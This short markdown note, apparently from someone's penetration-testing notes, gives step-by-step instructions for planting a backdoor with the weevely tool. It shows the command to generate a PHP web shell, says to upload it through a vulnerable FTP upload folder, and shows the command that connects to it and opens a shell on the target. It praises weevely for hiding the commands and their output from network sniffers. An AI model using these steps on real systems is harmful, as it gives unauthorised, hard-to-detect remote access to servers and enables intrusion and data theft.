## Creating a backdoor using weevely:
***Note: A vulnerable location that accepts file uploads must be present on the target machine***

This is a three step process, creating the backdoor file, uploading it to the target, and connecting to it.

1. ```weevely generate [PASSWORD] [FILE_LOCATION]``` will create the backdoor file. Be sure to give it a .php extension.
2. Upload this file to the target machine. I accomplished this using a vulnerable upload folder via ftp. Remember the path to this folder.
3. ```weevely [http(s)://[TARGET_IP]/[PATH_TO_FILE]] [PASSWORD]``` will create a connection to the backdoor file and open a shell on the target machine.

Using weevely is preferred because it obfuscates the commands run and their outputs from network sniffers.